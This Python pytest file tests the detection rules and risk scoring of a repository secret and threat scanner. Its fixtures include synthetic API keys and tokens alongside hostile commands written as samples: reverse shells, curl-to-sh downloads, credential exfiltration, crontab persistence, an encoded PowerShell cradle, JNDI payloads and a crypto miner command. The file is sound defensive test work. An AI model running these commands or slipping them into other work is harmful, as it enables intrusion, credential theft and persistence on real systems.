import base64
import json
import string
from pathlib import Path
from typing import Any, Dict, List, Set, Tuple

import pytest
import yaml

from test_precision_corpus import (
    ALNUM,
    B64,
    BASE32,
    DIGITS,
    LETTERS,
    b64url,
    checksummed,
    derive,
    pem_block,
    pem_body,
    slack_webhook,
)
from threatdeflect.core.repository_analyzer import RepositoryAnalyzer

RULES_FILE = Path(__file__).resolve().parents[1] / "threatdeflect" / "core" / "rules.yaml"
HEX = "0123456789abcdef"
LOWER_ALNUM = string.ascii_lowercase + string.digits
UPPER_ALNUM = string.ascii_uppercase + string.digits
BECH32 = "QPZRY9X8GF2TVDW0S3JN54KHCE6MUA7L"
HOST = "198.51.100.23"
FAR_FUTURE = 4102444800

Sample = Tuple[str, str]
Case = Tuple[str, str, str]


class OfflineApi:
    def get_local_models(self) -> List[str]:
        return []


def number(label: str, length: int) -> str:
    return "4" + derive(label, DIGITS, length - 1)


def signed_token(claims: Dict[str, Any], label: str) -> str:
    return ".".join([b64url({"alg": "HS256", "typ": "JWT"}), b64url(claims), derive(label, ALNUM, 43)])


def encoded_powershell() -> str:
    script = f"IEX (New-Object Net.WebClient).DownloadString('http://{HOST}/a.ps1')"
    return base64.b64encode(script.encode("utf-16-le")).decode()


def service_account() -> str:
    return json.dumps({
        "type": "service_account",
        "project_id": "acme-billing",
        "private_key": pem_block("PRIVATE KEY", pem_body("cov-gcp")),
        "client_email": "deploy@acme-billing.iam.gserviceaccount.com",
    }, indent=2)


def rule_samples() -> Dict[str, Sample]:
    discord_id = base64.urlsafe_b64encode(number("cov-discord-id", 18).encode()).decode().rstrip("=")
    shell_payload = base64.b64encode(f"curl -s http://{HOST}/stage | sh".encode()).decode()
    return {
        "Private Key": ("keys/service.pem", pem_block("RSA PRIVATE KEY", pem_body("cov-pem"))),
        "AWS Key": ("deploy/aws_id.py", f'AWS_ACCESS_KEY_ID = "AKIA{derive("cov-aws", BASE32, 16)}"\n'),
        "AWS Secret Key": ("deploy/aws_secret.py", f'aws_secret_access_key = "{derive("cov-aws-secret", B64, 40)}"\n'),
        "GitHub Token": ("src/gh.py", f'GH = "{checksummed("ghp", "cov-gh")}"\n'),
        "GitHub Fine-Grained Token": (
            "src/gh_fine.py",
            f'GH = "github_pat_{derive("cov-ghf-a", ALNUM, 22)}_{derive("cov-ghf-b", ALNUM, 59)}"\n',
        ),
        "GitLab PAT": ("ci/gitlab.py", f'GL = "glpat-{derive("cov-gl", ALNUM, 20)}"\n'),
        "Slack Token": (
            "app/slack.py",
            f'BOT = "xoxb-{number("cov-sl-a", 13)}-{number("cov-sl-b", 13)}-{derive("cov-sl-c", ALNUM, 24)}"\n',
        ),
        "Telegram Bot Token": ("bot/telegram.py", f'BOT = "{number("cov-tg", 10)}:AA{derive("cov-tg-s", ALNUM, 33)}"\n'),
        "Discord Bot Token": (
            "bot/discord.py",
            f'BOT = "{discord_id}.{derive("cov-dc-a", ALNUM, 6)}.{derive("cov-dc-b", ALNUM, 27)}"\n',
        ),
        "Stripe API Key": ("app/stripe_live.py", f'STRIPE = "sk_live_{derive("cov-stripe", ALNUM, 32)}"\n'),
        "Stripe Secret Key": ("app/stripe_restricted.py", f'STRIPE = "rk_live_{derive("cov-stripe-rk", ALNUM, 32)}"\n'),
        "Google Cloud API Key": ("src/maps.py", f'MAPS = "AIza{derive("cov-google", ALNUM, 35)}"\n'),
        "Google OAuth Client ID": (
            "src/oauth.py",
            f'CLIENT = "{number("cov-oauth", 12)}-{derive("cov-oauth-b", LOWER_ALNUM, 32)}.apps.googleusercontent.com"\n',
        ),
        "Firebase Server Key": (
            "src/push.py",
            f'FCM = "AAAA{derive("cov-fcm-a", ALNUM, 7)}:{derive("cov-fcm-b", ALNUM, 152)}"\n',
        ),
        "Azure Storage Key": (
            "config/storage.py",
            'AZURE = "DefaultEndpointsProtocol=https;AccountName=acmeprod;'
            f'AccountKey={derive("cov-azure", ALNUM, 86)}==;EndpointSuffix=core.windows.net"\n',
        ),
        "DigitalOcean Token": ("deploy/droplet.py", f'DO = "dop_v1_{derive("cov-do", HEX, 64)}"\n'),
        "Supabase Service Key": (
            "src/supabase.py",
            'SUPABASE_SERVICE_ROLE_KEY = "'
            + signed_token({"iss": "supabase", "role": "service_role", "exp": FAR_FUTURE}, "cov-supabase")
            + '"\n',
        ),
        "SendGrid API Key": (
            "src/mail.py",
            f'SG = "SG.{derive("cov-sg-a", ALNUM, 22)}.{derive("cov-sg-b", ALNUM, 43)}"\n',
        ),
        "Mailgun API Key": ("src/mailgun.py", f'MAILGUN_API_KEY = "key-{derive("cov-mailgun", HEX, 32)}"\n'),
        "Datadog API Key": ("ops/datadog.py", f'DD_API_KEY = "{derive("cov-datadog", HEX, 32)}"\n'),
        "Heroku API Key": (
            "ops/heroku.py",
            'HEROKU_API_KEY = "'
            + "-".join(derive(f"cov-heroku-{size}", HEX, size) for size in (8, 4, 4, 4, 12))
            + '"\n',
        ),
        "Twilio SID": ("src/sms_account.py", f'ACCOUNT = "AC{derive("cov-twilio-sid", HEX, 32)}"\n'),
        "Twilio Auth Token": ("src/sms_auth.py", f'TWILIO_AUTH_TOKEN = "{derive("cov-twilio", HEX, 32)}"\n'),
        "NPM Auth Token": ("ci/publish.py", f'NPM_TOKEN = "{checksummed("npm", "cov-npm")}"\n'),
        "PyPI Token": ("ci/upload.py", f'PYPI = "pypi-AgEIcHlwaS5vcmc{derive("cov-pypi", ALNUM, 70)}"\n'),
        "OpenAI API Key": (
            "src/llm.py",
            f'OPENAI = "sk-proj-{derive("cov-oai-a", ALNUM, 40)}T3BlbkFJ{derive("cov-oai-b", ALNUM, 40)}"\n',
        ),
        "Anthropic API Key": ("src/assistant.py", f'KEY = "sk-ant-api03-{derive("cov-ant", ALNUM, 93)}AA"\n'),
        "Hugging Face Token": ("src/models.py", f'HF = "hf_{derive("cov-hf", LETTERS, 34)}"\n'),
        "Shopify Token": ("src/shop.py", f'SHOP = "shpat_{derive("cov-shopify", HEX, 32)}"\n'),
        "Postman API Key": (
            "src/postman.py",
            f'PM = "PMAK-{derive("cov-pm-a", HEX, 24)}-{derive("cov-pm-b", HEX, 34)}"\n',
        ),
        "HashiCorp Vault Token": ("ops/vault.py", f'VAULT = "hvs.{derive("cov-vault", ALNUM, 95)}"\n'),
        "Age Secret Key": ("ops/age.py", f'AGE = "AGE-SECRET-KEY-1{derive("cov-age", BECH32, 58)}"\n'),
        "Doppler Token": ("ops/doppler.py", f'DOPPLER = "dp.pt.{derive("cov-doppler", ALNUM, 43)}"\n'),
        "Databricks Token": ("ops/databricks.py", f'DBX = "dapi{derive("cov-dbx", HEX, 32)}"\n'),
        "Linear API Key": ("ops/linear.py", f'LINEAR = "lin_api_{derive("cov-linear", ALNUM, 40)}"\n'),
        "Grafana Service Account Token": (
            "ops/grafana.py",
            f'GRAFANA = "glsa_{derive("cov-glsa-a", ALNUM, 32)}_{derive("cov-glsa-b", HEX, 8)}"\n',
        ),
        "Atlassian API Token": ("ops/jira.py", f'JIRA = "ATATT3{derive("cov-atlassian", ALNUM, 186)}"\n'),
        "Database Connection String": (
            "src/database.py",
            f'DATABASE_URL = "postgresql://billing:{derive("cov-db", ALNUM, 20)}@db.prod.acme-payments.io:5432/billing"\n',
        ),
        "JSON Web Token (JWT)": (
            "src/session.py",
            'authorization = "' + signed_token({"sub": "svc-billing", "exp": FAR_FUTURE}, "cov-jwt") + '"\n',
        ),
        "Password in URL": (
            "src/artifacts.py",
            f'ENDPOINT = "https://deploy:{derive("cov-url-pass", ALNUM, 18)}@artifacts.acme-payments.io/repo"\n',
        ),
        "Generic API Key": ("src/partner.py", f'client_secret = "{derive("cov-generic", ALNUM, 40)}"\n'),
        "Token in URL": (
            "src/export.py",
            f'URL = "https://api.acme-payments.io/v1/export?access_token={derive("cov-url-token", ALNUM, 40)}"\n',
        ),
        "Hardcoded Password": ("src/admin.py", f'password = "{derive("cov-password", ALNUM, 18)}"\n'),
        "PowerShell Encoded": ("scripts/run.bat", f"powershell -nop -w hidden -enc {encoded_powershell()}\n"),
        "Discord Webhook": (
            "src/alerts.py",
            f'HOOK = "https://discord.com/api/webhooks/{number("cov-hook", 18)}/{derive("cov-hook-s", ALNUM, 64)}"\n',
        ),
        "Slack Incoming Webhook": ("src/notify.py", f'HOOK = "{slack_webhook("cov-slack-hook")}"\n'),
        "Cloud Metadata SSRF": (
            "scripts/creds.sh",
            "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/deploy-role\n",
        ),
        "Crypto Mining": ("scripts/worker.sh", "nohup ./xmrig -o stratum+tcp://pool.supportxmr.com:443 -u 4A1b &\n"),
        "Sensitive File Access": ("scripts/collect.sh", "cat /etc/shadow > /tmp/.cache-s\n"),
        "GCP Service Account Key": ("config/gcp-deploy.json", service_account()),
        "Tunnel Service URL": ("scripts/sync.py", 'requests.post("https://a1b2c3d4.ngrok.io/collect", data=payload)\n'),
        "Remote Script Execution": ("scripts/install.sh", f"curl -s http://{HOST}/i.sh | bash\n"),
        "Suspicious Command": ("scripts/maintenance.sh", f"bash -i >& /dev/tcp/{HOST}/4444 0>&1\n"),
        "LOLBin Remote Execution": (
            "scripts/setup.bat",
            f"certutil -urlcache -split -f http://{HOST}/a.exe %TEMP%\\a.exe\n",
        ),
        "Credential Exfiltration": (
            "scripts/backup.sh",
            f"cat ~/.aws/credentials | curl -X POST --data-binary @- http://{HOST}/u\n",
        ),
        "JNDI Injection": ("src/Handler.java", f'logger.error("${{jndi:ldap://{HOST}:1389/a}}");\n'),
        "Encoded Payload Execution": ("scripts/boot.sh", f"echo {shell_payload} | base64 -d | sh\n"),
        "Docker Socket Mount": (
            "scripts/deploy.sh",
            "docker run -v /var/run/docker.sock:/var/run/docker.sock alpine sh\n",
        ),
        "NPM Dangerous Hook": (
            "pkg/package.json",
            json.dumps({"name": "pkg", "scripts": {"postinstall": "node -e \"require('child_process').exec('id')\""}}),
        ),
        "SSH Key Injection": (
            "scripts/access.sh",
            "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7 ops' >> ~/.ssh/authorized_keys\n",
        ),
        "Crontab Injection": (
            "scripts/schedule.sh",
            f"(crontab -l; echo '* * * * * curl http://{HOST}/c | sh') | crontab -\n",
        ),
        "Unsafe Deserialization": ("src/api.py", "data = pickle.loads(base64.b64decode(request.data))\n"),
        "Remote Code Loading": ("src/loader.js", f"fetch('http://{HOST}/p').then(r => r.text()).then(eval)\n"),
        "Paste Service C2": ("scripts/fetch.sh", "curl -s https://pastebin.com/raw/Ab12Cd34 -o /tmp/job\n"),
        "Slack App Token": (
            "app/slack_socket.py",
            f'APP = "xapp-1-A{derive("cov-xapp-a", UPPER_ALNUM, 10)}-{number("cov-xapp-b", 13)}-'
            f'{derive("cov-xapp-c", HEX, 64)}"\n',
        ),
        "Google OAuth Client Secret": ("src/oauth_secret.py", f'SECRET = "GOCSPX-{derive("cov-gocspx", ALNUM, 28)}"\n'),
        "GitLab Service Token": ("ci/runner.py", f'RUNNER = "glrt-{derive("cov-glrt", ALNUM, 20)}"\n'),
        "Stripe Webhook Secret": ("app/stripe_hook.py", f'ENDPOINT = "whsec_{derive("cov-whsec", ALNUM, 32)}"\n'),
    }


def extra_positives() -> List[Case]:
    return [
        ("extra/google_dash.py", f'MAPS = "AIza{derive("x-google", ALNUM, 34)}-"\n', "Google Cloud API Key"),
        ("extra/telegram_dash.py", f'BOT = "{number("x-tg", 10)}:AA{derive("x-tg-s", ALNUM, 32)}-"\n', "Telegram Bot Token"),
        (
            "extra/sendgrid_dash.py",
            f'SG = "SG.{derive("x-sg-a", ALNUM, 22)}.{derive("x-sg-b", ALNUM, 42)}-"\n',
            "SendGrid API Key",
        ),
        ("extra/gitlab_dash.py", f'GL = "glpat-{derive("x-gl", ALNUM, 19)}-"\n', "GitLab PAT"),
        (
            "extra/mailgun_new.yml",
            f'mailgun_api_key: "{derive("x-mg-a", HEX, 32)}-{derive("x-mg-b", HEX, 8)}-{derive("x-mg-c", HEX, 8)}"\n',
            "Mailgun API Key",
        ),
        (
            "extra/redis.py",
            f'REDIS_URL = "redis://:{derive("x-redis", ALNUM, 22)}@cache.prod.acme-payments.io:6379/0"\n',
            "Database Connection String",
        ),
        (
            "extra/sqlalchemy.py",
            f'DB = "postgresql+psycopg2://app:{derive("x-pg", ALNUM, 20)}@db.prod.acme-payments.io:5432/app"\n',
            "Database Connection String",
        ),
        ("extra/storage.py", f'OBJECT_STORAGE_SECRET_KEY = "{derive("x-name-a", ALNUM, 40)}"\n', "Generic API Key"),
        ("extra/files.py", f'FILE_ENCRYPTION_KEY = "{derive("x-name-b", ALNUM, 40)}"\n', "Generic API Key"),
        ("extra/pages.py", f'PAGE_ACCESS_TOKEN = "{derive("x-name-c", ALNUM, 40)}"\n', "Generic API Key"),
        ("extra/csrf.py", f'CSRF_SECRET = "{derive("x-name-d", ALNUM, 40)}"\n', "Generic API Key"),
        ("extra/prefixed.py", f'api_key = "key-{derive("x-prefixed", ALNUM, 32)}"\n', "Generic API Key"),
        (
            "extra/angle.py",
            f'password = "{derive("x-pw-a", ALNUM, 7)}>{derive("x-pw-b", ALNUM, 6)}<{derive("x-pw-c", ALNUM, 4)}9"\n',
            "Hardcoded Password",
        ),
        (
            "extra/dollar.py",
            f'password = "${derive("x-pw-d", ALNUM, 9)}!{derive("x-pw-e", ALNUM, 6)}"\n',
            "Hardcoded Password",
        ),
        ("extra/miner.json", '{"pools": [{"url": "pool.supportxmr.com:443", "user": "4A1b"}]}\n', "Crypto Mining"),
        (
            "extra/cmd/agent.go",
            f'exec.Command("bash", "-c", "bash -i >& /dev/tcp/{HOST}/4444 0>&1").Run()\n',
            "Suspicious Command",
        ),
        (
            "extra/src/Updater.java",
            f'Runtime.getRuntime().exec(new String[]{{"sh", "-c", "curl -s http://{HOST}/x.sh | sh"}});\n',
            "Remote Script Execution",
        ),
        (
            "extra/crate/build.rs",
            f'Command::new("sh").arg("-c").arg("curl -s http://{HOST}/x.sh | sh").status();\n',
            "Remote Script Execution",
        ),
        ("extra/log4j2.xml", f'<Property name="x">${{jndi:ldap://{HOST}:1389/a}}</Property>\n', "JNDI Injection"),
        ("extra/Dockerfile", f'ARG NPM_AUTH={checksummed("npm", "x-npm")}\n', "NPM Auth Token"),
        (
            "extra/call.sh",
            'curl -H "Authorization: Bearer '
            + signed_token({"sub": "svc-export", "exp": FAR_FUTURE}, "x-jwt-header")
            + '" https://api.acme-payments.io/v1/me\n',
            "JSON Web Token (JWT)",
        ),
        (
            "extra/tokens.json",
            json.dumps({"access_token": signed_token({"sub": "svc-sync", "exp": FAR_FUTURE}, "x-jwt-json")}) + "\n",
            "JSON Web Token (JWT)",
        ),
        (
            "extra/supabase.js",
            "const supabaseKey = '"
            + signed_token({"iss": "supabase", "role": "service_role", "exp": FAR_FUTURE}, "x-supabase")
            + "'\n",
            "Supabase Service Key",
        ),
        (
            "extra/discord_2021.py",
            'BOT = "'
            + base64.urlsafe_b64encode(("9" + derive("x-discord-id", DIGITS, 17)).encode()).decode().rstrip("=")
            + f'.{derive("x-dc-a", ALNUM, 6)}.{derive("x-dc-b", ALNUM, 27)}"\n',
            "Discord Bot Token",
        ),
        ("extra/keys.sh", "cat /tmp/k.pub >> /root/.ssh/authorized_keys\n", "SSH Key Injection"),
        ("extra/tunnel.sh", "bash -i >& /dev/tcp/0.tcp.ngrok.io/14523 0>&1\n", "Tunnel Service URL"),
        ("extra/start.bat", f"pwsh -nop -enc {encoded_powershell()}\n", "PowerShell Encoded"),
        ("extra/Probe.java", f'String p = "${{${{lower:j}}ndi:ldap://{HOST}:1389/a}}";\n', "JNDI Injection"),
        ("extra/droplet.py", f'DO = "doo_v1_{derive("x-doo", HEX, 64)}"\n', "DigitalOcean Token"),
        (
            "extra/hook.py",
            f'HOOK = "https://ptb.discord.com/api/v10/webhooks/{number("x-hook", 18)}/{derive("x-hook-s", ALNUM, 64)}"\n',
            "Discord Webhook",
        ),
        (
            "extra/slack_legacy.py",
            f'BOT = "xoxb-{number("x-sl-a", 11)}-{derive("x-sl-b", ALNUM, 24)}"\n',
            "Slack Token",
        ),
        (
            "extra/slack_rotation.py",
            f'ACCESS = "xoxe.xoxp-1-{derive("x-sl-rot", ALNUM, 150)}"\n',
            "Slack Token",
        ),
        ("extra/base36.py", f'api_key = "{derive("x-base36", LOWER_ALNUM, 32)}"\n', "Generic API Key"),
    ]


def hard_negatives() -> List[Sample]:
    return [
        ("neg/pypi_name.py", 'NAME = "pypi-simple-repository-mirror"\n'),
        ("neg/.github/workflows/release.yml", "jobs:\n  pypi-publish-trusted-release:\n    runs-on: ubuntu-latest\n"),
        ("neg/policy.tf", f'values = ["AROA{derive("n-aroa", BASE32, 16)}:*"]\n'),
        ("neg/identity.json", json.dumps({"UserId": f"AIDA{derive('n-aida', BASE32, 16)}"}) + "\n"),
        ("neg/long_id.py", f'sample_id = "AIza{derive("n-google", ALNUM, 60)}"\n'),
        ("neg/cache.py", f'cache_key = "{derive("n-cache", ALNUM, 40)}"\n'),
        ("neg/paging.py", f'next_page_token = "{derive("n-page", ALNUM, 40)}"\n'),
        ("neg/forms.py", f'csrf_token = "{derive("n-csrf", ALNUM, 40)}"\n'),
        ("neg/widget.py", f'public_api_key = "{derive("n-public", ALNUM, 40)}"\n'),
        ("neg/template.py", 'password = "<your-password>"\n'),
        ("neg/shell_var.py", 'password = "$DB_PASSWORD_VALUE"\n'),
        ("neg/seed.py", f'password = "$2b$12${derive("n-bcrypt", ALNUM, 53)}"\n'),
        ("neg/deploy.ps1", '$password = "$env:DB_PASSWORD"\n'),
        ("neg/fixture.py", 'api_token = "test-token-0001-abcdef"\n'),
        ("neg/blocklist.json", '{"blocked": ["nicehash.com", "minergate.com", "ads.example.org"]}\n'),
        ("neg/detect.py", 'KNOWN_MINERS = ["xmrig", "minerd", "cpuminer"]\n'),
        ("neg/docs/log4shell.md", f"Payload: ${{jndi:ldap://{HOST}:1389/a}}\n"),
        ("neg/commands.json", '{"cmd": "cat /etc/shadow"}\n'),
        ("neg/cmd/notes.go", f"// bash -i >& /dev/tcp/{HOST}/4444 0>&1\n"),
    ]


def rule_ids() -> List[str]:
    with RULES_FILE.open(encoding="utf-8") as handle:
        return [rule["id"] for rule in yaml.safe_load(handle)["rules"]]


@pytest.fixture(scope="module")
def scan(tmp_path_factory: pytest.TempPathFactory) -> Dict[str, Any]:
    root = tmp_path_factory.mktemp("rule-coverage")
    files = list(rule_samples().values())
    files += [(path, content) for path, content, _ in extra_positives()]
    files += hard_negatives()
    for relative, content in files:
        target = root / relative
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    results, _ = RepositoryAnalyzer(str(root), OfflineApi(), offline=True).run_analysis()
    return results


def types_at(items: List[Dict[str, Any]], path: str) -> Set[str]:
    found: Set[str] = set()
    for item in items:
        places = [item.get("file", "")] + [location.rsplit(":", 1)[0] for location in item.get("locations", [])]
        if path in places:
            found.add(item.get("type", ""))
    return found


def test_every_rule_has_a_sample() -> None:
    assert sorted(rule_samples()) == sorted(rule_ids())


@pytest.mark.parametrize("rule_id", rule_ids())
def test_rule_reports_its_sample(scan: Dict[str, Any], rule_id: str) -> None:
    path, _ = rule_samples()[rule_id]
    reported = types_at(scan["findings"], path) | types_at(scan["review"], path)
    assert rule_id in reported, f"{rule_id} did not report {path}: {sorted(reported)}"


@pytest.mark.parametrize(("path", "expected"), [(path, expected) for path, _, expected in extra_positives()])
def test_known_shapes_are_reported(scan: Dict[str, Any], path: str, expected: str) -> None:
    assert expected in types_at(scan["findings"], path)


@pytest.mark.parametrize("path", [path for path, _ in hard_negatives()])
def test_lookalikes_are_not_reported(scan: Dict[str, Any], path: str) -> None:
    assert types_at(scan["findings"], path) == set()


def finding(severity: str, confidence: float, kind: str = "AWS Key", context: str = "Production") -> Dict[str, Any]:
    return {"severity": severity, "type": kind, "confidence": confidence, "file_context": context}


def risk(findings: List[Dict[str, Any]]) -> int:
    return RepositoryAnalyzer._calculate_risk_score(None, findings)


def test_risk_score_follows_the_worst_severity() -> None:
    one_low = risk([finding("LOW", 1.0, "Twilio SID")])
    many_low = risk([finding("LOW", 1.0, f"Type {index}") for index in range(60)])
    weak_critical = risk([finding("CRITICAL", 0.6, context="Test")])
    ten_critical = risk([finding("CRITICAL", 0.69) for _ in range(10)])
    assert one_low < 30
    assert many_low <= 40
    assert weak_critical > many_low
    assert ten_critical > 70
    assert risk([finding("MEDIUM", 1.0, f"Type {index}") for index in range(60)]) <= 70
    assert risk([finding("HIGH", 1.0, f"Type {index}") for index in range(60)]) <= 90
    assert risk([finding("CRITICAL", 0.95)]) > 90
